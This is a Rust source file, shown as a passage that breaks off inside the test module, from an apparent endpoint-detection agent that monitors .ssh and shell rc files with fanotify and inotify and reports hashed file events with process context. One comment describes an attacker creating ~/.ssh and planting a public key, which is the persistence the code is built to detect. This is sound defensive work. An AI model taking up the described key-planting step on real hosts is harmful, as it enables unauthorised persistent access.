                    "文件监控: fanotify 监控数触及总预算（{MAX_TOTAL_WATCHES}），{root} 存在未打全的子目录，将在有余量时补标"
                );
                truncated_roots.insert(root.clone());
            }
        }
    }
    for parent in ssh_parent_dirs(targets) {
        n += fa_mark_parent(fd, &parent, MAX_TOTAL_WATCHES, &marked, &mut parent_marked);
    }
    if n == 0 {
        // SAFETY: fd 是上面 fanotify_init 刚返回的有效 fd，尚未放进 FaState，出错返回前关掉，之后不再使用。
        unsafe { libc::close(fd) };
        return Err(io::Error::new(io::ErrorKind::NotFound, "没有可监控的目标"));
    }
    let st = FaState {
        fd,
        roots: targets.to_vec(),
        marked,
        parent_marked,
        truncated_roots,
        mounts: HashMap::new(),
        warned_overflow: false,
        warned_resolve: false,
    };
    Ok((st, n))
}

/// 给 root 及其限深内的子目录打上 mark（受全局总预算 `budget` 约束，并原子拒绝符号链接替换），
/// 返回 `(这次新打上的目录, 是否因预算不足被截断)`。
fn fa_mark_tree(
    fd: RawFd,
    root: &str,
    max_depth: usize,
    budget: usize,
    marked: &mut HashSet<String>,
    parent_marked: &HashSet<String>,
) -> (Vec<String>, bool) {
    let remaining = budget.saturating_sub(marked.len() + parent_marked.len());
    let (dirs, truncated) =
        collect_subdirs_filtered(root, max_depth, remaining, |p| marked.contains(p));
    let mut fresh = Vec::new();
    for dir in dirs {
        if marked.contains(&dir) {
            continue;
        }
        let Ok(c) = std::ffi::CString::new(dir.as_str()) else {
            continue;
        };
        // SAFETY: fd 是调用方持有的有效 fanotify fd；c 是 NUL 结尾的 CString，调用期间一直存活；
        // dirfd 为 AT_FDCWD，路径按当前目录解析，内核只读路径；FAN_MARK_DONT_FOLLOW 原子拒绝软链替换。
        let rc = unsafe {
            libc::fanotify_mark(
                fd,
                libc::FAN_MARK_ADD | libc::FAN_MARK_ONLYDIR | libc::FAN_MARK_DONT_FOLLOW,
                FA_MARK_MASK,
                libc::AT_FDCWD,
                c.as_ptr(),
            )
        };
        if rc == 0 {
            marked.insert(dir.clone());
            fresh.push(dir);
        }
    }
    (fresh, truncated)
}

/// 给单个文件打 mark（shell rc 等单文件目标），成功返回 1。
/// 不加 FAN_MARK_ONLYDIR（那会把文件目标直接拒掉），也不带
/// FAN_EVENT_ON_CHILD——文件没有子项，事件本来就落在本体上。
/// 文件被删后内核自动摘 mark，删除事件本身能收到，周期补扫会为重建或原子替换的新 inode 补标。
fn fa_mark_file(
    fd: RawFd,
    path: &str,
    budget: usize,
    marked: &mut HashSet<String>,
    parent_marked: &HashSet<String>,
) -> usize {
    if marked.contains(path) || marked.len() + parent_marked.len() >= budget {
        return 0;
    }
    let Ok(c) = std::ffi::CString::new(path) else {
        return 0;
    };
    // SAFETY: 同 fa_mark_tree：fd 是有效 fanotify fd，c 是调用期间存活的 NUL 结尾 CString。
    let rc = unsafe {
        libc::fanotify_mark(
            fd,
            libc::FAN_MARK_ADD,
            FA_FILE_MARK_MASK,
            libc::AT_FDCWD,
            c.as_ptr(),
        )
    };
    if rc == 0 {
        marked.insert(path.to_string());
        1
    } else {
        0
    }
}

/// 给 `.ssh` 的父目录（用户家目录）打轻量 mark，仅订阅子项创建与移入以发现 `.ssh` 新建。
fn fa_mark_parent(
    fd: RawFd,
    dir: &str,
    budget: usize,
    marked: &HashSet<String>,
    parent_marked: &mut HashSet<String>,
) -> usize {
    if marked.contains(dir)
        || parent_marked.contains(dir)
        || marked.len() + parent_marked.len() >= budget
    {
        return 0;
    }
    let Ok(c) = std::ffi::CString::new(dir) else {
        return 0;
    };
    // SAFETY: 同 fa_mark_tree：fd 是有效 fanotify fd，c 是调用期间存活的 NUL 结尾 CString。
    let rc = unsafe {
        libc::fanotify_mark(
            fd,
            libc::FAN_MARK_ADD | libc::FAN_MARK_ONLYDIR | libc::FAN_MARK_DONT_FOLLOW,
            FA_PARENT_MARK_MASK,
            libc::AT_FDCWD,
            c.as_ptr(),
        )
    };
    if rc == 0 {
        parent_marked.insert(dir.to_string());
        1
    } else {
        0
    }
}

/// 补标消失又出现的目标、此前内核 mark 失败的子目录以及此前因总预算满而截断的根，
/// 全盘始终受全局 `MAX_TOTAL_WATCHES` 剩余预算约束，返回新打上 mark 的目录。
fn fa_reconcile(st: &mut FaState) -> Vec<String> {
    st.marked.retain(|path| std::path::Path::new(path).exists());
    st.parent_marked
        .retain(|path| std::path::Path::new(path).exists());
    let mut fresh = Vec::new();
    for root in st.roots.clone() {
        if std::path::Path::new(&root).is_file() {
            // 删后原地重建的文件可能复用同一 inode 号，路径还在不代表 mark 还在；
            // 直接重打，同一 inode 上 FAN_MARK_ADD 只合并 mask，幂等
            st.marked.remove(&root);
            fa_mark_file(
                st.fd,
                &root,
                MAX_TOTAL_WATCHES,
                &mut st.marked,
                &st.parent_marked,
            );
            st.truncated_roots.remove(&root);
        } else if open_dir_nofollow(&root).is_ok() {
            let (added, truncated) = fa_mark_tree(
                st.fd,
                &root,
                MAX_DEPTH,
                MAX_TOTAL_WATCHES,
                &mut st.marked,
                &st.parent_marked,
            );
            fresh.extend(added);
            if truncated {
                st.truncated_roots.insert(root);
            } else {
                st.truncated_roots.remove(&root);
            }
        }
    }
    for parent in ssh_parent_dirs(&st.roots) {
        fa_mark_parent(
            st.fd,
            &parent,
            MAX_TOTAL_WATCHES,
            &st.marked,
            &mut st.parent_marked,
        );
    }
    fresh
}

/// 一条解析后的 fanotify 事件。FID 模式下 fd 恒为 FAN_NOFD，路径靠 fid 还原。
struct FaEvent<'a> {
    mask: u64,
    pid: i32,
    fid: Option<Fid<'a>>,
}

/// FID 信息记录：fsid 定位挂载点，fh 是从 handle_bytes 字段起的
/// struct file_handle 内存（直接交给 open_by_handle_at），name 是
/// FAN_REPORT_NAME 附带的目录项名（仅建/删/移动这类涉名事件才有）。
struct Fid<'a> {
    fsid: (i32, i32),
    fh: &'a [u8],
    name: &'a str,
}

/// 解析一段 fanotify 读缓冲。fanotify_event_metadata 布局固定
/// （u32 event_len / u8 vers / u8 reserved / u16 metadata_len / u64 mask /
/// s32 fd / s32 pid，共 24 字节），其后是 info 记录链。逐字段按字节解析，
/// 不做指针强转，天然免疫对齐问题，也便于单测构造语料。
fn fa_parse(buf: &[u8]) -> Vec<FaEvent<'_>> {
    const MD_LEN: usize = 24;
    let mut out = Vec::new();
    let mut off = 0usize;
    while off + MD_LEN <= buf.len() {
        let event_len = u32::from_ne_bytes(buf[off..off + 4].try_into().unwrap()) as usize;
        let vers = buf[off + 4];
        let metadata_len = u16::from_ne_bytes(buf[off + 6..off + 8].try_into().unwrap()) as usize;
        let mask = u64::from_ne_bytes(buf[off + 8..off + 16].try_into().unwrap());
        let pid = i32::from_ne_bytes(buf[off + 20..off + 24].try_into().unwrap());
        // 版本不符或长度越界说明缓冲解析失步，剩下的不可信，直接丢弃
        if vers != libc::FANOTIFY_METADATA_VERSION
            || event_len < MD_LEN
            || off + event_len > buf.len()
        {
            break;
        }
        let end = off + event_len;
        let mut fid = None;
        let mut ioff = off + metadata_len.max(MD_LEN);
        while ioff + 4 <= end {
            // fanotify_event_info_header：u8 info_type / u8 pad / u16 len
            let info_type = buf[ioff];
            let len = u16::from_ne_bytes(buf[ioff + 2..ioff + 4].try_into().unwrap()) as usize;
            if len < 4 || ioff + len > end {
                break;
            }
            // fanotify_event_info_fid：hdr(4) + fsid(8) + handle_bytes(4)
            // + handle_type(4) + f_handle[handle_bytes] + name（可选，\0 结尾）
            // FID / DFID / DFID_NAME 三种 info_type 共用此布局，统一解析；
            // 涉名事件（建/删/移动）内核发的是 DFID(_NAME)，句柄是父目录的。
            // libc 尚未暴露后两个常量，按 linux/fanotify.h 的值定义
            const FAN_EVENT_INFO_TYPE_DFID: u8 = 2;
            const FAN_EVENT_INFO_TYPE_DFID_NAME: u8 = 3;
            let is_fid_family = info_type == libc::FAN_EVENT_INFO_TYPE_FID
                || info_type == FAN_EVENT_INFO_TYPE_DFID
                || info_type == FAN_EVENT_INFO_TYPE_DFID_NAME;
            if is_fid_family && len >= 20 {
                let rec = &buf[ioff..ioff + len];
                let fsid = (
                    i32::from_ne_bytes(rec[4..8].try_into().unwrap()),
                    i32::from_ne_bytes(rec[8..12].try_into().unwrap()),
                );
                let handle_bytes = u32::from_ne_bytes(rec[12..16].try_into().unwrap()) as usize;
                if 20 + handle_bytes <= len {
                    let raw_name = &rec[20 + handle_bytes..];
                    let z = raw_name
                        .iter()
                        .position(|&b| b == 0)
                        .unwrap_or(raw_name.len());
                    fid = Some(Fid {
                        fsid,
                        fh: &rec[12..20 + handle_bytes],
                        name: std::str::from_utf8(&raw_name[..z]).unwrap_or(""),
                    });
                }
            }
            ioff += len;
        }
        out.push(FaEvent { mask, pid, fid });
        off += event_len;
    }
    out
}

/// fanotify mask -> OCSF File Activity：1 Create / 3 Update / 4 Delete
/// （与 inotify 路径对齐：移入视同新建，移出视同删除；
/// 单文件目标的本体删除/移出也计删除）
fn fa_activity(mask: u64) -> u8 {
    match () {
        _ if mask & (libc::FAN_CREATE | libc::FAN_MOVED_TO) != 0 => 1,
        _ if mask
            & (libc::FAN_DELETE
                | libc::FAN_MOVED_FROM
                | libc::FAN_DELETE_SELF
                | libc::FAN_MOVE_SELF)
            != 0 =>
        {
            4
        }
        _ => 3,
    }
}

/// fanotify 挂载点 fd 缓存上限，避免长期持有过多挂载点 fd 阻塞 umount 或耗尽描述符。
const MAX_MOUNT_FDS: usize = 64;

/// 按 fsid 找挂载点 fd：遍历 /proc/self/mountinfo，用 statfs 的 f_fsid 与
/// 事件 fsid 对拍（man fanotify 示例的做法），命中后打开并缓存。
/// 注意必须 O_RDONLY：实测 WSL2 6.18 内核对 O_PATH 挂载 fd 的
/// open_by_handle_at 一律 EBADF，O_RDONLY 则正常，且 O_RDONLY 全平台通用。
fn mount_fd_for(mounts: &mut HashMap<(i32, i32), RawFd>, fsid: (i32, i32)) -> Option<RawFd> {
    if let Some(&fd) = mounts.get(&fsid) {
        return Some(fd);
    }
    let table = std::fs::read_to_string("/proc/self/mountinfo").ok()?;
    for line in table.lines() {
        // "-" 之前第 5 个字段是挂载点（含空格的路径会被转义成 \040，忽略此边角）
        let Some(mp) = line
            .split(" - ")
            .next()
            .unwrap_or("")
            .split_whitespace()
            .nth(4)
        else {
            continue;
        };
        let Ok(c) = std::ffi::CString::new(mp) else {
            continue;
        };
        // SAFETY: libc::statfs 只含整数字段（f_fsid 也是两个 int），全零是合法值，随后整体由内核填写。
        let mut sf: libc::statfs = unsafe { std::mem::zeroed() };
        // SAFETY: c 是 NUL 结尾的 CString，sf 是栈上独占的 statfs，statfs 只在调用期间写入它。
        if unsafe { libc::statfs(c.as_ptr(), &mut sf) } != 0 {
            continue;
        }
        // f_fsid 就是两个 c_int（glibc __fsid_t），按字节取，
        // 不依赖 libc 内部类型 fsid_t 的字段定义
        // SAFETY: f_fsid 在 glibc / musl 里都是 `struct { int __val[2]; }`，与 [i32; 2] 大小、对齐一致，
        // 指针由 &raw const 取自已初始化的 sf，读 8 字节不越界，任意位模式都是合法的 i32。
        let val: [i32; 2] = unsafe { std::ptr::read(&raw const sf.f_fsid as *const [i32; 2]) };
        if (val[0], val[1]) != fsid {
            continue;
        }
        // SAFETY: c 是 NUL 结尾的 CString，调用期间存活；返回值在下面检查，成功的 fd 交给 mounts 缓存持有。
        let fd = unsafe { libc::open(c.as_ptr(), libc::O_RDONLY | libc::O_CLOEXEC) };
        if fd >= 0 {
            if mounts.len() >= MAX_MOUNT_FDS {
                for (_, old_fd) in mounts.drain() {
                    // SAFETY: mounts 独占已缓存的挂载点 fd，满时清空并逐一关闭。
                    unsafe { libc::close(old_fd) };
                }
            }
            mounts.insert(fsid, fd);
            return Some(fd);
        }
    }
    None
}

/// 把 FID 记录还原成完整路径：open_by_handle_at 打开句柄，读
/// /proc/self/fd 符号链接得对象路径；涉名事件（建/删/移动）fid 指向父目录，
/// 再拼上 name。句柄失效（对象已删）、找不到挂载点或权限不足（缺 CAP_DAC_READ_SEARCH）返回错误。
fn fa_resolve(mounts: &mut HashMap<(i32, i32), RawFd>, fid: &Fid) -> io::Result<String> {
    let mfd = mount_fd_for(mounts, fid.fsid)
        .ok_or_else(|| io::Error::new(io::ErrorKind::NotFound, "找不到挂载点"))?;
    // SAFETY: mfd 是 mount_fd_for 缓存的有效挂载点 fd；fid.fh 来自 fa_parse，从 handle_bytes 字段起
    // 完整覆盖 struct file_handle 的 8 字节头与 handle_bytes 字节的句柄（解析时已校验
    // 20 + handle_bytes ≤ 记录长度），且借用自调用期间存活的读缓冲。内核只读这个结构、
    // 按字节拷贝，不要求对齐；转成 *mut 只是迎合 C 签名，不会被写入。
    let fd = unsafe {
        libc::open_by_handle_at(
            mfd,
            fid.fh.as_ptr() as *mut libc::file_handle,
            libc::O_PATH | libc::O_CLOEXEC,
        )
    };
    if fd < 0 {
        let err = io::Error::last_os_error();
        if matches!(err.raw_os_error(), Some(libc::ESTALE | libc::EBADF))
            && let Some(old_fd) = mounts.remove(&fid.fsid)
        {
            // SAFETY: 句柄或挂载点已失效，移除缓存并关闭独占的旧 fd，下次再按需重建。
            unsafe { libc::close(old_fd) };
        }
        return Err(err);
    }
    let base =
        std::fs::read_link(format!("/proc/self/fd/{fd}")).map(|p| p.to_string_lossy().into_owned());
    // SAFETY: fd 是上面 open_by_handle_at 成功返回、只由本函数持有的 fd，读完链接就关，之后不再使用。
    unsafe { libc::close(fd) };
    let base = base?;
    Ok(if fid.name.is_empty() {
        base
    } else {
        format!("{}/{}", base.trim_end_matches('/'), fid.name)
    })
}

/// 拿一个真实目标走一遍还原路径，只有明确没权限（EPERM）才算不可用：
/// 其他失败可能只是这一个文件系统不支持句柄，不能让整台主机丢掉进程上下文。
fn fa_check_resolve(targets: &[String]) -> io::Result<()> {
    let Some((fsid, fh)) = targets.iter().find_map(|t| path_handle(t)) else {
        return Ok(());
    };
    let fid = Fid {
        fsid,
        fh: &fh,
        name: "",
    };
    let mut mounts = HashMap::new();
    let resolved = fa_resolve(&mut mounts, &fid);
    for mfd in mounts.into_values() {
        // SAFETY: mounts 是本函数独占的，里面的 fd 由 mount_fd_for 打开，各关一次，之后不再使用。
        unsafe { libc::close(mfd) };
    }
    match resolved {
        Err(e) if e.raw_os_error() == Some(libc::EPERM) => Err(e),
        _ => Ok(()),
    }
}

/// 路径的 fsid 与文件句柄，布局同 fanotify 的 FID 记录；文件系统不支持句柄返回 None。
fn path_handle(path: &str) -> Option<((i32, i32), Vec<u8>)> {
    const HEADER: usize = 8; // u32 handle_bytes + i32 handle_type
    const MAX_HANDLE: usize = 128; // 内核的 MAX_HANDLE_SZ
    let c = std::ffi::CString::new(path).ok()?;
    let mut fh = vec![0u8; HEADER + MAX_HANDLE];
    fh[..4].copy_from_slice(&(MAX_HANDLE as u32).to_ne_bytes());
    let mut mount_id = 0;
    // SAFETY: c 是 NUL 结尾的 CString；fh 开头写明了句柄容量 MAX_HANDLE，缓冲区正好是头部加这么多字节，
    // 内核最多写这么多，按字节拷贝不要求对齐；mount_id 是栈上独占的 c_int。三者调用期间都存活。
    let rc = unsafe {
        libc::name_to_handle_at(
            libc::AT_FDCWD,
            c.as_ptr(),
            fh.as_mut_ptr().cast(),
            &mut mount_id,
            0,
        )
    };
    if rc != 0 {
        return None;
    }
    // SAFETY: libc::statfs 只含整数字段，全零是合法值，随后由内核填写。
    let mut sf: libc::statfs = unsafe { std::mem::zeroed() };
    // SAFETY: c 是 NUL 结尾的 CString，sf 是栈上独占的 statfs，statfs 只在调用期间写入它。
    if unsafe { libc::statfs(c.as_ptr(), &mut sf) } != 0 {
        return None;
    }
    // SAFETY: 同 mount_fd_for：f_fsid 就是两个 c_int，读 8 字节不越界，任意位模式都是合法的 i32。
    let val: [i32; 2] = unsafe { std::ptr::read(&raw const sf.f_fsid as *const [i32; 2]) };
    Some(((val[0], val[1]), fh))
}

fn fa_run(mut st: FaState, agent_id: &str, sink: &EventSink, stop: &Stop) {
    let mut buf = [0u8; 65536];
    let mut last_rescan = Instant::now();
    while !stop.requested() {
        // fd 是 FAN_NONBLOCK：先 poll 等事件再读，避免空转
        let mut pfd = libc::pollfd {
            fd: st.fd,
            events: libc::POLLIN,
            revents: 0,
        };
        // SAFETY: &mut pfd 指向栈上单个 pollfd，nfds 传 1 与之相符，poll 只在调用期间读写它。
        let prc = unsafe { libc::poll(&mut pfd, 1, EVENT_POLL_TIMEOUT_MS) };
        if prc < 0 {
            if io::Error::last_os_error().raw_os_error() == Some(libc::EINTR) {
                continue;
            }
            break;
        }
        if last_rescan.elapsed() >= TARGET_RESCAN_INTERVAL {
            let fresh = fa_reconcile(&mut st);
            last_rescan = Instant::now();
            if !backfill(&fresh, agent_id, sink) {
                fa_close(st);
                return;
            }
        }
        if prc == 0 {
            continue;
        }
        // SAFETY: buf 是栈上独占的可写数组，长度如实传 buf.len()；st.fd 是 FaState 持有的有效 fanotify fd。
        let n = unsafe { libc::read(st.fd, buf.as_mut_ptr().cast(), buf.len()) };
        if n == 0 {
            break;
        }
        if n < 0 {
            match io::Error::last_os_error().raw_os_error() {
                Some(libc::EINTR) | Some(libc::EAGAIN) => continue,
                _ => break,
            }
        }
        for ev in fa_parse(&buf[..n as usize]) {
            if ev.mask & libc::FAN_Q_OVERFLOW != 0 {
                if !st.warned_overflow {
                    st.warned_overflow = true;
                    eprintln!("文件监控: fanotify 队列溢出，部分文件事件丢失");
                }
                continue;
            }
            let Some(fid) = ev.fid else {
                continue;
            };
            let Ok(path) = fa_resolve(&mut st.mounts, &fid) else {
                if !st.warned_resolve {
                    st.warned_resolve = true;
                    eprintln!("文件监控: fanotify 句柄解析失败，部分事件缺路径被跳过");
                }
                continue;
            };
            // 新建/移入的子目录（含家目录下新建的 .ssh 目标根）动态补打 mark（受深度与总预算限制）
            if ev.mask & libc::FAN_ONDIR != 0
                && ev.mask & (libc::FAN_CREATE | libc::FAN_MOVED_TO) != 0
                && let Some(d) = rel_depth(&st.roots, &path)
                && d <= MAX_DEPTH
            {
                super::sshkeys::notify_if_relevant(&path);
                // 删后原地重建的目录可能复用同一 inode 号，无法据此判断是否替换过：
                // 新建/移入一律作废该路径及其子树的打标记录，整棵重打（同一 inode 上重打幂等）
                let prefix = format!("{path}/");
                st.marked.retain(|p| *p != path && !p.starts_with(&prefix));
                let (fresh, truncated) = fa_mark_tree(
                    st.fd,
                    &path,
                    MAX_DEPTH - d,
                    MAX_TOTAL_WATCHES,
                    &mut st.marked,
                    &st.parent_marked,
                );
                if truncated
                    && let Some(owner) = owning_root(&st.roots, &path)
                    && st.truncated_roots.insert(owner.to_string())
                {
                    eprintln!(
                        "文件监控: fanotify 动态补标 {path} 触及总预算（{MAX_TOTAL_WATCHES}），已标记 {owner} 待余量补标"
                    );
                }
                if !backfill(&fresh, agent_id, sink) {
                    fa_close(st);
                    return;
                }
            }
            // 父目录 mark 仅用于发现 .ssh 新建：只有父目录在 parent_marked 中且不在监控根下的无关子项才跳过，
            // 符号链接或挂载点解析后与 roots 字面不一致的原有监控事件仍照常上报
            if fa_is_parent_only_noise(&st.roots, &st.parent_marked, &path) {
                continue;
            }
            if super::liveness::files_pulse(&path) {
                continue;
            }
            let activity = fa_activity(ev.mask);
            // pid <= 0 是内核侧事件，没有可回填的肇事者
            let (released, event) = if ev.pid > 0 {
                file_event_proc(agent_id, &path, activity, ev.pid as u32)
            } else {
                (Vec::new(), file_event(agent_id, &path, activity))
            };
            for launch in released {
                if !sink.send(launch) {
                    fa_close(st);
                    return;
                }
            }
            if !sink.send(event) {
                fa_close(st);
                return;
            }
        }
    }
    fa_close(st);
}

fn fa_close(st: FaState) {
    // SAFETY: fa_close 按值吃掉 FaState，st.fd 只会在这里关闭一次，之后无人再用。
    unsafe { libc::close(st.fd) };
    for (_, fd) in st.mounts {
        // SAFETY: mounts 里每个 fd 都是 mount_fd_for 打开后只插入一次的，随 FaState 一起按值消费，各关一次。
        unsafe { libc::close(fd) };
    }
}

/// 判断 fanotify 事件是否属于家目录 parent mark 产生的无关子项噪音：
/// 只有当事件路径的父目录在 `parent_marked` 里、且该路径不在任何监控根下时才跳过；
/// 其余事件（如符号链接、bind mount 解析后不匹配 `roots` 前缀的目标事件）保持原样上报。
fn fa_is_parent_only_noise(roots: &[String], parent_marked: &HashSet<String>, path: &str) -> bool {
    if parent_marked.is_empty() {
        return false;
    }
    let trimmed = path.trim_end_matches('/');
    let Some(parent) = std::path::Path::new(trimmed)
        .parent()
        .map(|p| p.to_string_lossy())
    else {
        return false;
    };
    parent_marked.contains(parent.as_ref()) && rel_depth(roots, trimmed).is_none()
}

// ---------------- 事件组装 ----------------

/// 新挂上的目录里已有的文件补报为新建。目录是启动后才出现的（攻击者 `mkdir -p ~/.ssh`
/// 紧接着写公钥），挂上之前写进去的文件不会再有事件，不补就永远漏了。
/// 只对补挂的目录做；启动时已有的文件是基线，不上报。拿不到肇事进程，只报路径。
fn backfill(dirs: &[String], agent_id: &str, sink: &EventSink) -> bool {
    for dir in dirs {
        let Ok(rd) = std::fs::read_dir(dir) else {
            continue;
        };
        for e in rd.flatten() {
            if e.file_type().is_ok_and(|t| t.is_file())
                && !sink.send(file_event(agent_id, &e.path().to_string_lossy(), 1))
            {
                return false;
            }
        }
    }
    true
}

/// inotify 路径的事件：只有路径与动作，没有进程上下文。
fn file_event(agent_id: &str, path: &str, activity: u8) -> AgentEvent {
    super::sshkeys::notify_if_relevant(path);
    let mut raw = serde_json::json!({
        "activity_id": activity,
        "file": { "path": path },
    });
    super::hash::attach_file_hashes(&mut raw["file"], path, activity);
    base_event(agent_id, SystemTime::now(), raw, String::new(), None, None)
}

/// fanotify 路径的事件：按元数据里的肇事者 pid 回填进程上下文。
/// 进程可能已退场（写后即退），/proc 读不到就给空字段，路径事件仍要上报。
fn file_event_proc(
    agent_id: &str,
    path: &str,
    activity: u8,
    pid: u32,
) -> (Vec<AgentEvent>, AgentEvent) {
    file_event_with(agent_id, path, activity, pid, |pid| {
        super::sshsession::of(pid, None)
    })
}

fn file_event_with(
    agent_id: &str,
    path: &str,
    activity: u8,
    pid: u32,
    login_of: impl FnOnce(u32) -> Option<Option<super::sshsession::Bound>>,
) -> (Vec<AgentEvent>, AgentEvent) {
    let at = SystemTime::now();
    super::sshkeys::notify_if_relevant(path);
    let exe = std::fs::read_link(format!("/proc/{pid}/exe"))
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_default();
    let name = std::fs::read_to_string(format!("/proc/{pid}/comm"))
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    let username = username_of(pid);
    let mut raw = serde_json::json!({
        "activity_id": activity,
        "file": { "path": path },
        "process": {
            "pid": pid,
            "name": name,
            "file": { "path": exe },
        },
    });
    super::hash::attach_file_hashes(&mut raw["file"], path, activity);
    // 先认身份再等登录：等的这段时间写入者可能退场，pid 也可能换了主人
    let (released, guid, parent_guid) = match registered(pid) {
        Some((me, parent, released)) => {
            let (guid, parent_guid) = with_registered(&mut raw, &me, parent.as_ref());
            (released, guid, parent_guid)
        }
        None => (Vec::new(), None, None),
    };
    if let Some(Some(session)) = login_of(pid) {
        raw["login_session"] = (*session).clone();
    }
    (
        released,
        base_event(agent_id, at, raw, username, guid, parent_guid),
    )
}

/// 写入者在进程注册表里的身份与登记时的父进程。先按创建时间确认 pid 上还是登记过的那个进程实例，
/// 再要求注册表里同一个 GUID：写完就退出、pid 已复用、还没处理到它的启动事件、轮询降级（注册表不共享）
/// 时都查不到，字段留空，不拿别的进程顶替。
/// 创建时间跨 exec 不变：写完立刻原地 exec 的进程，对上的是 exec 之后那次登记——fanotify 只给 pid，分不出来
fn registered(pid: u32) -> Option<(Known, Option<Known>, Vec<AgentEvent>)> {
    let guid = crate::process_identity::current(pid)?;
    let live = super::registry::live()?;
    let mut registry = live.lock().unwrap_or_else(|e| e.into_inner());
    let me = registry.known(pid).filter(|k| k.guid == guid)?;
    // 写入者或它的祖先的启动事件若被周期折叠压着，当场取出并在文件事件之前先发，
    // 否则文件事件先到达时 GUID 指向的启动事件尚未入库，祖先链第一跳就会断开
    registry.reveal(pid);
    let released = registry.take_outbox();
    Some((me, registry.parent_of(pid), released))
}

/// 补上注册表里的进程上下文：GUID、命令行、平台指令与父进程（名字、路径、命令行、GUID），
/// 与进程事件同一写法。返回事件信封上的进程与父进程 GUID
fn with_registered(
    raw: &mut serde_json::Value,
    me: &Known,
    parent: Option<&Known>,
) -> (Option<String>, Option<String>) {
    let proc = &mut raw["process"];
    proc["uid"] = me.guid.to_string().into();
    if let Some(cmd_line) = &me.cmd_line {
        proc["cmd_line"] = cmd_line.as_str().into();
    }
    if let Some(p) = parent {
        let pp = &mut proc["parent_process"];
        pp["uid"] = p.guid.to_string().into();
        if !p.name.is_empty() {
            pp["name"] = p.name.as_str().into();
        }
        if let Some(exe) = &p.exe {
            pp["file"] = serde_json::json!({ "path": exe });
        }
        if let Some(cmd_line) = &p.cmd_line {
            pp["cmd_line"] = cmd_line.as_str().into();
        }
    }
    if let Some(id) = &me.command {
        raw["platform_command"] = serde_json::json!({ "uid": id.as_ref() });
    }
    (
        Some(me.guid.to_string()),
        parent.map(|p| p.guid.to_string()),
    )
}

fn base_event(
    agent_id: &str,
    at: SystemTime,
    raw: serde_json::Value,
    username: String,
    process_guid: Option<String>,
    parent_process_guid: Option<String>,
) -> AgentEvent {
    AgentEvent {
        agent_id: agent_id.to_string(),
        ts_unix_ns: at.duration_since(UNIX_EPOCH).unwrap_or_default().as_nanos() as i64,
        class_uid: CLASS_FILE_ACTIVITY,
        process_guid: process_guid.unwrap_or_default(),
        parent_process_guid: parent_process_guid.unwrap_or_default(),
        username,
        conn_tuple: String::new(),
        raw_json: raw.to_string(),
        dropped_events: 0,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Arc;
    use std::sync::atomic::AtomicU64;
    use tokio::sync::mpsc;

    fn test_sink() -> (EventSink, mpsc::Receiver<AgentEvent>) {
        let (tx, rx) = mpsc::channel(16);
        (
            EventSink {
                tx,
                dropped: Arc::new(AtomicU64::new(0)),
                health: crate::health::Health::new(),
                generation: 0,
            },
            rx,
        )
    }

    fn temp_root(tag: &str) -> std::path::PathBuf {
        std::env::temp_dir().join(format!("openxdr_fswatch_{tag}_{}", std::process::id()))
    }

    #[test]
    fn watch_reports_file_change() {
        let dir = temp_root("basic");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir(&dir).unwrap();
        let dir_s = dir.to_str().unwrap().to_string();

        let (fd, watched, truncated) = ino_init(std::slice::from_ref(&dir_s)).unwrap();
        let (sink, mut rx) = test_sink();
        std::thread::spawn(move || {
            ino_run(
                fd,
                watched,
                truncated,
                vec![dir_s],
                "agent-t",
                &sink,
                &Stop::default(),
            )
        });

        std::fs::write(dir.join("evil.txt"), b"x").unwrap();

        let ev = rx.blocking_recv().expect("应收到文件事件");
        assert_eq!(ev.class_uid, CLASS_FILE_ACTIVITY);
        assert!(ev.username.is_empty(), "inotify 路径没有进程上下文");
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["path"], dir.join("evil.txt").to_str().unwrap());
        assert_eq!(v["activity_id"], 1);
        assert!(v.get("process").is_none());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn file_event_attaches_sha256_and_tlsh_for_create_and_update() {
        let dir = temp_root("hashes");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("payload.bin");
        let content: Vec<u8> = (0..4096u32)
            .map(|i| (i.wrapping_mul(31) % 251) as u8)
            .collect();
        std::fs::write(&path, &content).unwrap();
        let p = path.to_str().unwrap();

        let create: serde_json::Value =
            serde_json::from_str(&file_event("agent-t", p, 1).raw_json).unwrap();
        assert_eq!(create["file"]["sha256"].as_str().map(str::len), Some(64));
        assert_eq!(create["file"]["tlsh"].as_str().map(str::len), Some(70));

        let update: serde_json::Value =
            serde_json::from_str(&file_event("agent-t", p, 3).raw_json).unwrap();
        assert_eq!(update["file"]["sha256"], create["file"]["sha256"]);
        assert_eq!(update["file"]["tlsh"], create["file"]["tlsh"]);

        // 删除时文件可能已不存在：不算哈希、不填字段
        std::fs::remove_file(&path).unwrap();
        let delete: serde_json::Value =
            serde_json::from_str(&file_event("agent-t", p, 4).raw_json).unwrap();
        assert!(delete["file"].get("sha256").is_none());
        assert!(delete["file"].get("tlsh").is_none());

        // fanotify 路径同样补哈希
        let pid = std::process::id();
        let (_, ev) = file_event_proc("agent-t", p, 1, pid);
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert!(
            v["file"].get("sha256").is_none(),
            "文件已删，进程路径也算不出哈希"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn file_event_proc_attaches_hashes_of_existing_file() {
        let dir = temp_root("proc-hashes");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("payload.bin");
        let content: Vec<u8> = (0..4096u32)
            .map(|i| (i.wrapping_mul(31) % 251) as u8)
            .collect();
        std::fs::write(&path, &content).unwrap();
        let p = path.to_str().unwrap();
        let (_, ev) = file_event_proc("agent-t", p, 3, std::process::id());
        let v: serde_json::Value = serde_json::from_str(&ev.raw_json).unwrap();
        assert_eq!(v["file"]["sha256"].as_str().map(str::len), Some(64));
        assert_eq!(v["file"]["tlsh"].as_str().map(str::len), Some(70));
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// 等一会儿，收下这段时间里上报的文件路径
    fn paths_within(rx: &mut mpsc::Receiver<AgentEvent>, wait_ms: u64) -> Vec<String> {
        std::thread::sleep(std::time::Duration::from_millis(wait_ms));
        let mut out = Vec::new();
        while let Ok(ev) = rx.try_recv() {
